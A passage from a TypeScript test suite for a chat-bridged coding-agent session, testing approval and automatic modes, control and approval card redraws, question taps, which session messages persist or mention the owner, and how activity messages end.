      failed: 'redraw_control',
    };
    const actual: Record<string, string> = {};
    for (const example of EXAMPLE_NAMES) {
      const play = EXAMPLES[example]();
      // `WebFetch` is asked about in both modes, so no approval is decided by the switch.
      if (example === 'waiting') play.policy = () => ({ verdict: 'ask', rule: 'network' });
      actual[example] = words(play.send(setMode('auto')));
      assert.equal(play.state.record.mode, 'auto', example);
    }
    assert.deepEqual(actual, expected);
  });

  it('redraws the control card where one is posted when the mode stays as it is, in every example state, and changes nothing else', () => {
    // What the owner asks for, with the button of the card and with the command: the mode the
    // session has, and automatic mode on a machine that has none.
    const asks: [how: string, input: SessionInput, autoAvailable: boolean, word: Saying | undefined][] = [
      ['the mode the session has, with the button', setMode('ask', false), true, undefined],
      [
        'the mode the session has, with the command',
        setMode('ask', true),
        true,
        { kind: 'mode_is', mode: 'ask' },
      ],
      [
        'automatic mode where there is none, with the button',
        setMode('auto', false),
        false,
        { kind: 'auto_unavailable' },
      ],
      [
        'automatic mode where there is none, with the command',
        setMode('auto', true),
        false,
        { kind: 'auto_unavailable' },
      ],
    ];
    for (const [how, input, autoAvailable, word] of asks) {
      for (const example of EXAMPLE_NAMES) {
        const play = EXAMPLES[example]();
        play.autoAvailable = autoAvailable;
        const before = play.state;
        const posted = before.record.controlTs !== undefined;
        const label = `${how}, in ${example}`;
        // Only a session that has just been created has no card: every other example has one.
        assert.equal(posted, example !== 'dormant', label);
        // The card is drawn again where it stands, in front of what is said.
        assert.deepEqual(
          play.send(input),
          [
            ...(posted ? [{ type: 'redraw_control' }] : []),
            ...(word === undefined ? [] : [{ type: 'say', what: word, durable: false, mention: false }]),
          ],
          label,
        );
        // The mode, the agent, the activity message and what waits are what they were.
        assert.deepEqual(play.state, before, label);
        assert.deepEqual(play.state.controlDrawn, posted ? { mode: 'ask' } : undefined, label);
      }
    }
  });

  it('puts a control card right that shows another mode than the session has: the click on its button and the command both draw it again', () => {
    // A session in automatic mode, as a later run reads it from the store. Its card stands in
    // the thread; should it still show approval mode, its button asks for the mode the session
    // has, and so does the owner who types the command.
    const read = (): Play =>
      new Play(recordOf({ mode: 'auto', agentSessionId: AGENT_SESSION, controlTs: CONTROL_TS }));
    const clicked = read();
    assert.deepEqual(clicked.send(setMode('auto', false)), [{ type: 'redraw_control' }]);
    const typed = read();
    assert.deepEqual(typed.send(setMode('auto', true)), [
      { type: 'redraw_control' },
      { type: 'say', what: { kind: 'mode_is', mode: 'auto' }, durable: false, mention: false },
    ]);
    for (const play of [clicked, typed]) {
      assert.equal(play.state.record.mode, 'auto');
      assert.deepEqual(play.state.controlDrawn, { mode: 'auto' });
      assert.equal(play.stage, 'dormant');
    }
    // So it is for the card of a session that a machine without automatic mode runs in approval
    // mode: the button of a card that still shows automatic mode asks for approval mode.
    const without = new Play(recordOf({ mode: 'ask', controlTs: CONTROL_TS }));
    without.autoAvailable = false;
    assert.deepEqual(without.send(setMode('ask', false)), [{ type: 'redraw_control' }]);
  });

  it('draws no card again whose place the record does not know: the card that is on its way was drawn with the mode the session has', () => {
    const play = dormant();
    play.send(begin());
    assert.equal(play.state.record.controlTs, undefined);
    assert.deepEqual(play.send(setMode('ask', false)), []);
    assert.deepEqual(play.send(setMode('ask', true)), [
      { type: 'say', what: { kind: 'mode_is', mode: 'ask' }, durable: false, mention: false },
    ]);
    // The card arrives as it was said, which is as the session is: nothing is drawn again.
    assert.deepEqual(play.send({ type: 'posted', slot: 'control', ref: ref(CONTROL_TS) }), []);
    assert.deepEqual(play.send(setMode('ask', false)), [{ type: 'redraw_control' }]);
  });

  it('is the one input that redraws the control card for a mode that stays as it is: the approve-and-automatic button and the retraction of a first message leave the card as it is', () => {
    // A request that automatic mode still asks about stays open through the switch, with the
    // button it was posted with. Pressed in automatic mode, the button approves and switches nothing.
    const play = waiting({}, 'WebFetch');
    play.send(setMode('auto'));
    assert.equal(play.stage, 'waiting_approval');
    assert.equal(openApproval(play).record.offers.includes('approve_auto'), true);
    const effects = play.send(click(approvalId(play), 'approve_auto'));
    assert.equal(words(effects), 'decide:approved start:turn activity start:tick');
    assert.equal(play.state.record.mode, 'auto');

    // The first message of a task in approval mode is taken back: the mode has nowhere to go back to.
    const queuedNow = queued();
    assert.equal(queuedNow.state.record.controlTs, CONTROL_TS);
    assert.equal(
      words(queuedNow.send(retract('m-1'))),
      'say:retracted slot_release done:cancelled stop:tick',
    );
    assert.equal(queuedNow.state.record.mode, 'ask');
  });

  it('forgets when the mode before took effect, and remembers what the agent reports for the new one', () => {
    const play = running();
    play.send({ type: 'mode_applied', when: 'next_turn' });
    assert.equal(play.state.modeApplies, 'next_turn');
    assert.deepEqual(play.state.controlDrawn, { mode: 'ask', applies: 'next_turn' });
    play.send(setMode('auto'));
    assert.equal(play.state.modeApplies, undefined);
    assert.deepEqual(play.state.controlDrawn, { mode: 'auto' });
    // `now` shows nothing the card does not show already.
    assert.deepEqual(play.send({ type: 'mode_applied', when: 'now' }), []);
    assert.equal(play.state.modeApplies, 'now');
    assert.deepEqual(play.send({ type: 'mode_applied', when: 'next_turn' }), [{ type: 'redraw_control' }]);
    assert.deepEqual(play.send({ type: 'mode_applied', when: 'next_turn' }), []);
    assert.deepEqual(play.send({ type: 'mode_applied', when: 'now' }), [{ type: 'redraw_control' }]);
    assert.deepEqual(play.send({ type: 'mode_applied', when: untyped<'now'>('soon') }), []);
    assert.equal(play.state.modeApplies, 'now');
  });
});

// ----------------------------------------------------------------------------- a question by a second tap

describe('question', () => {
  /** The message that was tapped. */
  const ON = ref(OTHER_TS);

  /** Every example state, built with a mode and with or without automatic mode on the machine. */
  const BUILD: Readonly<Record<Example, (setup: Setup) => Play>> = {
    dormant,
    queued,
    opening,
    running,
    // A request that is asked about in both modes, so that one is open whatever the mode is.
    waiting: (setup) => waiting(setup, 'WebFetch'),
    idle,
    closing,
    stopping,
    failed,
  };

  /** The one thing a tap on a question says: the card drawn again where it was tapped. */
  function drawnAgain(what: Saying, mention: boolean): SessionEffect {
    return { type: 'say', what, durable: false, mention };
  }

  it('on the control card, asked where the card offers the switch to automatic mode: the card is drawn as the question at the message that was tapped, in every example state, and nothing else changes', () => {
    for (const example of EXAMPLE_NAMES) {
      const play = BUILD[example]({});
      const before = play.state;
      assert.deepEqual(
        play.send(question('control', true, ON)),
        [drawnAgain({ kind: 'control', redraw: { on: ON, asking: true } }, false)],
        example,
      );
      // No mode is switched, nothing is decided, no timer is touched and nothing is remembered.
      assert.deepEqual(play.state, before, example);
    }
  });

  it('on the control card, asked where the card offers no switch to automatic mode: it is answered as a click on the switch itself is, which switches nothing there', () => {
    // The mode of the session, whether the machine has automatic mode, and what is said.
    const rows: readonly (readonly [Mode, boolean, Saying['kind'] | '-'])[] = [
      ['auto', true, '-'],
      ['auto', false, 'auto_unavailable'],
      ['ask', false, 'auto_unavailable'],
    ];
    for (const [mode, autoAvailable, saidKind] of rows) {
      for (const example of EXAMPLE_NAMES) {
        const label = `mode ${mode}, automatic mode ${autoAvailable}, in ${example}`;
        const setup: Setup = { record: { mode }, autoAvailable };
        const play = BUILD[example](setup);
        const clicked = BUILD[example](setup);
        const effects = play.send(question('control', true, ON));
        assert.deepEqual(effects, clicked.send(setMode('auto', false)), label);
        assert.deepEqual(
          of(effects, 'say').map((effect) => effect.what),
          saidKind === '-' ? [] : [{ kind: saidKind }],
          label,
        );
        assert.equal(play.state.record.mode, mode, label);
        assert.deepEqual(of(effects, 'agent_set_mode'), [], label);
      }
    }
  });

  it('on the control card, asked in a session whose record holds a mode this version does not know: nothing is switched and the card is put right, where a click on the switch itself would switch', () => {
    // The types rule such a mode out; a record that came from somewhere else can hold one.
    const setup: Setup = { record: { mode: untyped<Mode>('plan') } };
    for (const example of EXAMPLE_NAMES) {
      const play = BUILD[example](setup);
      const placed = play.state.record.controlTs !== undefined;
      const effects = play.send(question('control', true, ON));
      assert.deepEqual(effects, placed ? [{ type: 'redraw_control' }] : [], example);
      assert.equal(play.state.record.mode, 'plan', example);
      // The click the tap stands in front of is the one that switches, and no other.
      const clicked = BUILD[example](setup);
      clicked.send(setMode('auto', false));
      assert.equal(clicked.state.record.mode, 'auto', example);
    }
  });

  it('on the control card, cancelled: the card is drawn without the question at the message that was tapped, in every example state and whatever the mode is by then', () => {
    for (const mode of ['ask', 'auto'] as const) {
      for (const autoAvailable of [true, false]) {
        for (const example of EXAMPLE_NAMES) {
          const label = `mode ${mode}, automatic mode ${autoAvailable}, in ${example}`;
          const play = BUILD[example]({ record: { mode }, autoAvailable });
          const before = play.state;
          assert.deepEqual(
            play.send(question('control', false, ON)),
            [drawnAgain({ kind: 'control', redraw: { on: ON, asking: false } }, false)],
            label,
          );
          assert.deepEqual(play.state, before, label);
        }
      }
    }
  });

  it('on the card of an approval that is open and offers to approve and switch: the card is drawn again at the message that was tapped, with its mention, as the question or without it, and the approval stays as open as it was', () => {
    for (const asking of [true, false]) {
      const play = waiting();
      const open = openApproval(play);
      assert.deepEqual(open.record.offers, ['approve', 'deny', 'approve_auto']);
      const before = play.state;
      const timers = [...play.timers.keys()];
      assert.deepEqual(play.send(question({ approval: open.record.id }, asking, ON)), [
        drawnAgain({ kind: 'approval', approvalId: open.record.id, redraw: { on: ON, asking } }, true),
      ]);
      assert.deepEqual(play.state, before);
      assert.deepEqual([...play.timers.keys()], timers, 'the reminder and the expiry of the approval go on');
    }
  });

  it('names the approval that was tapped where several are open', () => {
    const play = running();
    play.play(ask(requestOf('Bash')), ask(requestOf('Edit')));
    const [first, second] = play.state.approvals;
    assert.ok(first && second);
    assert.deepEqual(play.send(question({ approval: second.record.id }, true, ON)), [
      drawnAgain({ kind: 'approval', approvalId: second.record.id, redraw: { on: ON, asking: true } }, true),
    ]);
    assert.equal(play.state.approvals.length, 2);
  });

  it('on the card of an approval, does nothing where the approval does not offer to approve and switch, is decided, or is not known', () => {
    // A machine without automatic mode, and a request that leaves the sandbox: neither offers the third choice.
    const without = waiting({ autoAvailable: false });
    const escalated = running();
    escalated.send(ask(requestOf('Bash', { escalation: true })));
    for (const play of [without, escalated]) {
      const open = openApproval(play);
      assert.deepEqual(open.record.offers, ['approve', 'deny']);
      for (const asking of [true, false]) {
        const before = play.state;
        assert.deepEqual(play.send(question({ approval: open.record.id }, asking, ON)), []);
        assert.deepEqual(play.state, before);
      }
    }
    const decided = waiting();
    const id = approvalId(decided);
    decided.send(click(id, 'deny'));
    for (const approval of [id, 'apr-unknown', 'constructor']) {
      for (const asking of [true, false]) {
        assert.deepEqual(decided.send(question({ approval }, asking, ON)), [], approval);
      }
    }
  });

  it('decides and switches nothing, in any example state: no approval is stored, no agent is told or answered, no card is redrawn for good and no timer is set', () => {
    for (const example of EXAMPLE_NAMES) {
      for (const asking of [true, false]) {
        const play = BUILD[example]({});
        const cards: QuestionCard[] = [
          'control',
          { approval: play.state.approvals[0]?.record.id ?? 'apr-none' },
        ];
        for (const card of cards) {
          const effects = play.send(question(card, asking, ON));
          assert.deepEqual(
            effects.filter((effect) => effect.type !== 'say'),
            [],
            `${example}: something else than a card that is drawn again`,
          );
          for (const effect of of(effects, 'say')) {
            assert.deepEqual([effect.durable, 'slot' in effect], [false, false], example);
            assert.ok(effect.what.kind === 'control' || effect.what.kind === 'approval', example);
          }
          assert.equal(play.state.record.mode, 'ask', example);
        }
      }
    }
  });

  it('leaves the click it stands in front of what it is: asked or not, the switch to automatic mode and the approval that switches do what they do, and a question that was cancelled left nothing behind', () => {
    // The taps that come in front of the click, on the control card and on the card of the approval.
    const before: readonly (readonly [string, (play: Play) => SessionInput[]])[] = [
      ['no tap', () => []],
      [
        'the question asked',
        (play) => [question('control', true, ON), question({ approval: approvalId(play) }, true)],
      ],
      [
        'the question asked, cancelled and asked again',
        (play) => [
          question('control', true, ON),
          question('control', false, ON),
          question('control', true, ON),
          question({ approval: approvalId(play) }, true),
          question({ approval: approvalId(play) }, false),
          question({ approval: approvalId(play) }, true),
        ],
      ],
    ];
    const clicks: readonly (readonly [string, (play: Play) => SessionInput])[] = [
      ['the switch to automatic mode', () => setMode('auto', false)],
      ['the approval that switches', (play) => click(approvalId(play), 'approve_auto')],
    ];
    /** A turn that waits for the owner with the same request under the same call, every time it is built. */
    const asked = (): Play => {
      const play = running();
      play.send({ type: 'permission', callId: 'call-same', request: requestOf('Bash', { id: 'req-same' }) });
      play.send(posted(approvalId(play)));
      return play;
    };
    for (const [what, make] of clicks) {
      const plain = asked();
      const expected = plain.send(make(plain));
      for (const [taps, tapsOf] of before) {
        const play = asked();
        play.play(...tapsOf(play));
        assert.deepEqual(play.send(make(play)), expected, `${what} after ${taps}`);
        assert.deepEqual(play.state, plain.state, `${what} after ${taps}`);
        assert.equal(play.state.record.mode, 'auto', what);
      }
    }
  });

  it('is an input of the owner: it sets the time of the last activity, and nothing else of the record', () => {
    for (const card of ['control', { approval: 'apr-1' }] as const) {
      const play = waiting();
      play.pass(MINUTE);
      const before = play.state.record;
      play.send(question(card === 'control' ? card : { approval: approvalId(play) }, true, ON));
      assert.deepEqual(play.state.record, { ...before, activeAt: play.now });
    }
  });

  it('hands on the place of the message that was tapped and nothing else of what names it', () => {
    const play = waiting();
    const on = untyped<MessageRef>({ ...ON, text: 'a text that came with the event', threadTs: THREAD_TS });
    const [effect] = of(play.send(question('control', true, on)), 'say');
    assert.deepEqual(effect?.what, { kind: 'control', redraw: { on: ON, asking: true } });
  });

  it('changes nothing, and says so in the log, where it does not say which card, whether it asks, or which message was tapped', () => {
    const malformed: unknown[] = [
      { type: 'question', card: 'control', asking: true },
      { type: 'question', card: 'control', asking: true, on: null },
      { type: 'question', card: 'control', asking: true, on: { channel: CHANNEL } },
      { type: 'question', card: 'control', asking: true, on: { channel: '', ts: OTHER_TS } },
      { type: 'question', card: 'control', asking: 'true', on: ON },
      { type: 'question', card: 'control', on: ON },
      { type: 'question', card: 'activity', asking: true, on: ON },
      { type: 'question', asking: true, on: ON },
      { type: 'question', card: null, asking: true, on: ON },
      { type: 'question', card: { approval: 7 }, asking: true, on: ON },
      { type: 'question', card: { approval: '' }, asking: false, on: ON },
    ];
    for (const input of malformed) {
      const play = waiting();
      const before = play.state;
      const effects = play.send(untyped<SessionInput>(input));
      assert.deepEqual(
        effects.map((effect) => (effect.type === 'log' ? [effect.level, effect.message] : effect.type)),
        [['warn', 'an input that is not what its type says']],
        JSON.stringify(input),
      );
      assert.equal(play.state, before, JSON.stringify(input));
    }
  });
});

// ----------------------------------------------------------------------------- what is said

/**
 * Every message of a session: what makes the session say it, whether it is kept across a restart
 * until it is posted, and whether it mentions the owner.
 */
const SAID: readonly [
  kind: Saying['kind'],
  when: string,
  produce: () => SessionEffect[],
  durable: boolean,
  mention: boolean,
][] = [
  ['control', 'a session begins', () => dormant().send(begin()), false, false],
  [
    'approval',
    'the agent asks for something the owner decides',
    () => running().send(ask(requestOf('Bash'))),
    false,
    true,
  ],
  [
    'approval_reminder',
    'an approval has waited for the reminder time',
    () => {
      const play = waiting();
      play.pass(LIMITS.approvalReminderMs);
      return play.send(fire(`remind:${approvalId(play)}`));
    },
    false,
    true,
  ],
  [
    'approval_unshowable',
    'the card of an approval cannot be posted',
    () => {
      const play = running();
      play.send(ask(requestOf('Bash')));
      return play.send({ type: 'post_failed', slot: { approval: approvalId(play) } });
    },
    false,
    true,
  ],
  ['answer', 'a turn completes at once', () => running().play(text('done'), completed), true, false],
  [
    'answer',
    'a turn completes one millisecond before it counts as long',
    () => {
      const play = running();
      play.pass(LIMITS.mentionAfterMs - 1);
      return play.play(text('done'), completed);
    },
    true,
    false,
  ],
  [
    'answer',
    'a turn completes when it counts as long',
    () => {
      const play = running();
      play.pass(LIMITS.mentionAfterMs);
      return play.play(text('done'), completed);
    },
    true,
    true,
  ],
  [
    'answer',
    'a turn completes where every answer mentions the owner',
    () => running({ limits: { mentionAfterMs: 0 } }).play(text('done'), completed),
    true,
    true,
  ],
  [
    'no_answer',
    'a turn completes at once without having written anything',
    () => running().send(completed),
    true,
    false,
  ],
  [
    'no_answer',
    'a long turn completes without having written anything',
    () => {
      const play = running();
      play.pass(LIMITS.mentionAfterMs);
      return play.send(completed);
    },
    true,
    true,
  ],
  [
    'turn_failed',
    'a turn fails',
    () => running().send(turnEnd('failed', { error: { class: 'server', message: 'overloaded' } })),
    true,
    true,
  ],
  ['stopped', 'a turn the owner stopped has ended', () => stopping().send(ended), true, false],
  [
    'stopped',
    'the owner stops a task that waits for a slot to go on with its conversation',
    () => played(new Play(recordOf({ agentSessionId: AGENT_SESSION })), reply('m-2')).send(stop('owner')),
    true,
    false,
  ],
  [
    'cancelled_before_start',
    'the owner stops a task that waits for a slot and has not begun',
    () => queued().send(stop('owner')),
    true,
    false,
  ],
  [
    'cancelled_before_start',
    'the owner stops a task whose agent is being opened for the first time, and the agent has ended',
    () => opening().play(stop('owner'), opened, ended),
    true,
    false,
  ],
  [
    'stopped',
    'a turn a shutdown stopped has ended',
    () => running().play(stop('shutdown'), ended),
    true,
    true,
  ],
  [
    'stopped',
    'a turn that ran out of time has ended',
    () => {
      const play = running();
      play.pass(LIMITS.turnTimeoutMs);
      return play.play(fire('turn'), ended);
    },
    true,
    true,
  ],
  [
    'stopped',
    'a turn whose approval expired has ended',
    () => {
      const play = waiting();
      play.pass(LIMITS.approvalTtlMs);
      return play.play(fire(`expire:${approvalId(play)}`), ended);
    },
    true,
    true,
  ],
  ['agent_died', 'the agent died and has ended', () => running().play(fatal(true), ended), true, true],
  [
    'agent_died',
    'the stream of an agent ends in the middle of a turn that nothing had stopped',
    () => running().send(ended),
    true,
    true,
  ],
  [
    'open_failed',
    'the agent cannot be opened',
    () => opening().send({ type: 'open_failed', message: 'no such binary' }),
    true,
    true,
  ],
  [
    'cannot_continue',
    'a reply in a conversation that is lost, which is kept',
    () => failed().send(reply('m-2')),
    true,
    false,
  ],
  [
    'cannot_continue',
    'a continue in a conversation that is lost and keeps a message',
    () => played(failed(), reply('m-2')).send(resume),
    true,
    false,
  ],
  [
    'cannot_continue',
    'a continue in a conversation that is lost and keeps no message',
    () => failed().send(resume),
    false,
    false,
  ],
  [
    'nothing_to_continue',
    'a continue in a session that knows no conversation and keeps no message',
    () => dormant().send(resume),
    false,
    false,
  ],
  [
    'nothing_to_continue',
    'a continue while the agent of a conversation the owner dropped is closing',
    () => played(idle(), fresh).send(resume),
    false,
    false,
  ],
  ['fresh_start', 'the owner starts afresh', () => idle().send(fresh), false, false],
  ['busy', 'the owner starts afresh while a turn runs', () => running().send(fresh), false, false],
  ['nothing_running', 'the owner stops what is not running', () => idle().send(stop('owner')), false, false],
  [
    'nothing_running',
    'the owner stops a session at rest in which nothing waits',
    () => dormant().send(stop('owner')),
    false,
    false,
  ],
  [
    'waiting_dropped',
    'the owner stops a session at rest in which messages wait',
    () => resting('m-1', 'm-2').send(stop('owner')),
    true,
    false,
  ],
  [
    'project_gone',
    'the project of a session at rest in which messages wait is gone',
    () => resting('m-1', 'm-2').send(projectGone),
    true,
    false,
  ],
  [
    'project_gone',
    'the project of a session at rest in which nothing waits is gone',
    () => dormant().send(projectGone),
    false,
    false,
  ],
  [
    'project_gone',
    'the project of a session at rest in which the continue message alone waits is gone',
    () => continueWaiting().send(projectGone),
    false,
    false,
  ],
  [
    'mode_changed',
    'the owner switches the mode with the command',
    () => running().send(setMode('auto', true)),
    false,
    false,
  ],
  [
    'mode_is',
    'the owner asks for the mode the session has',
    () => running().send(setMode('ask', true)),
    false,
    false,
  ],
  [
    'auto_unavailable',
    'the owner asks for automatic mode where there is none',
    () => running({ autoAvailable: false }).send(setMode('auto')),
    false,
    false,
  ],
  [
    'daily_cap',
    'a message on a day whose cap is used up, which is kept',
    () => {
      const play = idle();
      play.tokensToday = LIMITS.dailyTokenCap;
      return play.send(reply('m-2'));
    },
    true,
    false,
  ],
  [
    'daily_cap',
    'a continue on a day whose cap is used up, in a session that keeps a message',
    () => {
      const play = resting('m-1');
      play.tokensToday = LIMITS.dailyTokenCap;
      return play.send(resume);
    },
    true,
    false,
  ],
  [
    'daily_cap',
    'a continue on a day whose cap is used up, in a session that keeps no message',
    () => {
      const play = idle();
      play.tokensToday = LIMITS.dailyTokenCap;
      return play.send(resume);
    },
    false,
    false,
  ],
  [
    'daily_cap',
    'the agent has opened for a queued task on a day whose cap is used up',
    () => {
      const play = opening();
      play.tokensToday = LIMITS.dailyTokenCap;
      return play.send(opened);
    },
    true,
    true,
  ],
  [
    'retracted',
    'the owner takes a waiting message back',
    () => queued().send({ type: 'retract', messageId: 'm-1' }),
    false,
    false,
  ],
  [
    'send_again',
    'a message did not reach the agent',
    () => running().send({ type: 'send_failed', id: 'm-1' }),
    false,
    false,
  ],
  [
    'offline_gap',
    'the machine was away during a turn',
    () => running().send({ type: 'wake', awayMs: MINUTE }),
    false,
    false,
  ],
  [
    'policy_denied',
    'the policy refuses a protected path',
    () => running().send(ask(requestOf('Secret'))),
    false,
    false,
  ],
];

/** Every saying by name: a saying added to the contract has to be added here, and to `SAID`. */
const SAYINGS: Readonly<Record<Saying['kind'], true>> = {
  control: true,
  approval: true,
  approval_reminder: true,
  approval_unshowable: true,
  answer: true,
  no_answer: true,
  turn_failed: true,
  stopped: true,
  cancelled_before_start: true,
  agent_died: true,
  open_failed: true,
  cannot_continue: true,
  nothing_to_continue: true,
  fresh_start: true,
  busy: true,
  nothing_running: true,
  waiting_dropped: true,
  project_gone: true,
  mode_changed: true,
  mode_is: true,
  auto_unavailable: true,
  daily_cap: true,
  retracted: true,
  send_again: true,
  offline_gap: true,
  policy_denied: true,
};

describe('what a session says', () => {
  for (const [kind, when, produce, durable, mention] of SAID) {
    const kept = durable ? 'kept across a restart' : 'not kept across a restart';
    const pinged = mention ? 'mentions the owner' : 'mentions nobody';
    it(`${kind}, when ${when}: ${kept}, ${pinged}`, () => {
      const effect = sayOf(produce(), kind);
      assert.equal(effect.durable, durable);
      assert.equal(effect.mention, mention);
    });
  }

  it('covers every saying', () => {
    assert.deepEqual([...new Set(SAID.map((row) => row[0]))].sort(), Object.keys(SAYINGS).sort());
  });

  it('asks for the place of the control card and of an approval card, and of nothing else', () => {
    for (const [kind, when, produce] of SAID) {
      const effect = sayOf(produce(), kind);
      const slot =
        kind === 'control'
          ? 'control'
          : effect.what.kind === 'approval'
            ? { approval: effect.what.approvalId }
            : undefined;
      assert.deepEqual(effect.slot, slot, `${kind} when ${when}`);
      assert.equal('slot' in effect, slot !== undefined, `${kind} when ${when}`);
    }
  });

  it('says the answer as the agent wrote it, and what is missing from its start', () => {
    const play = running();
    play.play(
      text('I will look.'),
      agent({ type: 'step', id: 'tool-1', phase: 'start', label: 'Read a.ts' }),
      agent({ type: 'step', id: 'tool-1', phase: 'end', label: 'Read a.ts' }),
      text('First part.'),
      text('  Second part, <@U0000000009> as written.  '),
    );
    const effects = play.send(completed);
    assert.deepEqual(sayOf(effects, 'answer').what, {
      kind: 'answer',
      text: 'First part.\n\n  Second part, <@U0000000009> as written.  ',
      dropped: 0,
    });
  });

  it('says how much of an answer that was too long to keep is missing from its start', () => {
    const play = running();
    play.send(text('a'.repeat(ANSWER_KEPT + 100)));
    const what = sayOf(play.send(completed), 'answer').what;
    assert.equal(what.dropped, 100);
    assert.equal(what.text.length, ANSWER_KEPT);
  });

  it('says why a turn did not complete: the class of the error, and without one what the outcome says', () => {
    const rows: [SessionInput, Saying][] = [
      [
        turnEnd('failed', { error: { class: 'credentials', message: 'no access' } }),
        { kind: 'turn_failed', errorClass: 'credentials', message: 'no access' },
      ],
      [
        turnEnd('failed', { error: { class: 'throttled', message: 'slow down' } }),
        { kind: 'turn_failed', errorClass: 'throttled', message: 'slow down' },
      ],
      [
        turnEnd('limit', { error: { class: 'network', message: 'unreachable' } }),
        { kind: 'turn_failed', errorClass: 'network', message: 'unreachable' },
      ],
      [turnEnd('failed'), { kind: 'turn_failed', errorClass: 'unknown', message: '' }],
      [turnEnd('interrupted'), { kind: 'turn_failed', errorClass: 'interrupted', message: '' }],
      [turnEnd('limit'), { kind: 'turn_failed', errorClass: 'limit', message: '' }],
      [
        turnEnd('failed', { error: untyped({ class: 'meltdown', message: 'something else' }) }),
        { kind: 'turn_failed', errorClass: 'unknown', message: 'something else' },
      ],
      [
        turnEnd('interrupted', { error: untyped({ class: 7, message: 9 }) }),
        { kind: 'turn_failed', errorClass: 'interrupted', message: '' },
      ],
      [turnEnd(untyped('exploded')), { kind: 'turn_failed', errorClass: 'unknown', message: '' }],
    ];
    for (const [input, what] of rows) {
      const play = running();
      play.send(text('half an answer'));
      const effects = play.send(input);
      assert.deepEqual(
        of(effects, 'say').map((effect) => effect.what),
        [what],
      );
      assert.equal(play.stage, 'idle');
    }
  });
});

// ----------------------------------------------------------------------------- the end of the activity message

/** Every way the activity message ends: with the numbers of a turn (its outcome), or with how the wait ended. */
const ENDS: readonly [when: string, produce: () => Play, how: string][] = [
  ['the owner stops a queued session', () => played(queued(), stop('owner')), 'ended cancelled'],
  [
    'the owner takes the only message of a queued session back',
    () => played(queued(), { type: 'retract', messageId: 'm-1' }),
    'ended cancelled',
  ],
  ['a shutdown stops a queued session', () => played(queued(), stop('shutdown')), 'ended interrupted'],
  ['the thread of a queued session is gone', () => played(queued(), threadGone), 'ended interrupted'],
  [
    'the agent opens after the owner took every message back',
    () => played(opening(), { type: 'retract', messageId: 'm-1' }, opened),
    'ended cancelled',
  ],
  [
    'the agent opens after the owner stopped the session',
    () => played(opening(), stop('owner'), opened),
    'ended cancelled',
  ],
  [
    'the agent opens after a shutdown began',
    () => played(opening(), stop('shutdown'), opened),
    'ended interrupted',
  ],
  [
    'the agent opens after the thread was gone',
    () => played(opening(), threadGone, opened),
    'ended interrupted',
  ],
  // Not `interrupted`: the card for that says that a restart of the bridge cut the turn.
  [
    'the agent opens on a day whose cap is used up',
    () => {
      const play = opening();
      play.tokensToday = LIMITS.dailyTokenCap;
      return played(play, opened);
    },
    'ended cancelled',
  ],
  [
    'the agent cannot be opened',
    () => played(opening(), { type: 'open_failed', message: 'no such binary' }),
    'ended failed',
  ],
  [
    'the agent cannot be opened after the owner stopped the session',
    () => played(opening(), stop('owner'), { type: 'open_failed', message: 'no such binary' }),
    'ended cancelled',
  ],
  [
    'the agent cannot be opened after a shutdown began',
    () => played(opening(), stop('shutdown'), { type: 'open_failed', message: 'no such binary' }),
    'ended interrupted',
  ],
  ['a turn completes', () => played(running(), completed), 'finished completed'],
  ['a turn fails', () => played(running(), turnEnd('failed')), 'finished failed'],
  ['a turn reaches a limit of the agent', () => played(running(), turnEnd('limit')), 'finished limit'],
  ['a turn is interrupted', () => played(running(), turnEnd('interrupted')), 'finished interrupted'],
  [
    'a turn that is being stopped ends',
    () => played(stopping(), turnEnd('interrupted')),
    'finished interrupted',
  ],
  [
    'a turn that is being stopped completes all the same',
    () => played(stopping(), completed),
    'finished completed',
  ],
  ['the agent dies during a turn', () => played(running(), fatal(true)), 'finished failed'],
  ['the agent ends during a turn', () => played(running(), ended), 'finished interrupted'],
  ['the agent ends while its turn is being stopped', () => played(stopping(), ended), 'finished interrupted'],
];

/** `play` after `inputs`. */
function played(play: Play, ...inputs: SessionInput[]): Play {
  play.play(...inputs);
  return play;
}

describe('the end of the activity message', () => {
  for (const [when, produce, how] of ENDS) {
    it(`${when}: ${how}`, () => {
      const play = produce();
      const last = play.steps.at(-1);
      assert.ok(last);
      const done = only(of(last.effects, 'activity_done'), 'end of the activity message');
      const actual =
        done.finished === undefined ? `ended ${done.ended}` : `finished ${done.finished.outcome}`;
      assert.equal(actual, how);
      assert.equal('finished' in done, done.finished !== undefined);
      assert.equal('ended' in done, done.ended !== undefined);
      // Finished means: its last state, the tick stopped, and its place forgotten.
      assert.deepEqual(last.effects[last.effects.indexOf(done) + 1], {
        type: 'timer',
        name: 'tick',
        ms: null,
      });
      assert.equal(last.before.record.activityTs, ACTIVITY_TS);
      assert.equal(play.state.record.activityTs, undefined);
      assert.equal(play.state.activity, false);
    });
  }

  it('carries the numbers of the turn that ended', () => {
    const play = running();
    play.play(
      agent({ type: 'step', id: 'tool-1', phase: 'start', label: 'Read a.ts' }),
      agent({ type: 'step', id: 'tool-1', phase: 'end', label: 'Read a.ts' }),
      agent({ type: 'step', id: 'tool-2', phase: 'start', label: 'Bash ls' }),
      agent({ type: 'usage', inputTokens: 1200, outputTokens: 340, cachedInputTokens: 1000, costUsd: 0.25 }),
    );
    play.pass(90 * SECOND);
    const done = only(of(play.send(completed), 'activity_done'), 'end of the activity message');
    assert.deepEqual(done, {
      type: 'activity_done',
      finished: {
        outcome: 'completed',
        durationMs: 90 * SECOND,
        stepCount: 2,
        inputTokens: 1200,
        outputTokens: 340,
        costUsd: 0.25,
      },
    });
  });

  it('is shown again for the turn that follows, and for a session that queues up again', () => {
    const more = played(running(), turnEnd('completed', { more: true }));
    assert.equal(more.state.activity, true);
    const again = played(stopping(), reply('m-2'), ended);
    assert.equal(again.stage, 'queued');
    assert.equal(again.state.activity, true);
  });
});

// ----------------------------------------------------------------------------- generated sequences

/** mulberry32: small and the same on every machine, so a failing seed can be replayed. */
function seeded(seed: number): () => number {
  let state = seed >>> 0;
  return () => {
    state = (state + 0x6d2b79f5) >>> 0;
    let mixed = state;
    mixed = Math.imul(mixed ^ (mixed >>> 15), mixed | 1);
    mixed ^= mixed + Math.imul(mixed ^ (mixed >>> 7), mixed | 61);
    return ((mixed ^ (mixed >>> 14)) >>> 0) / 4_294_967_296;
  };
}

type Dice = {
  int(min: number, max: number): number;
  pick<Item>(items: readonly Item[]): Item;
  chance(probability: number): boolean;
};

function dice(seed: number): Dice {
  const next = seeded(seed);
  const int = (min: number, max: number): number => min + Math.floor(next() * (max - min + 1));
  return {
    int,
    pick: <Item>(items: readonly Item[]): Item => items[int(0, items.length - 1)] as Item,
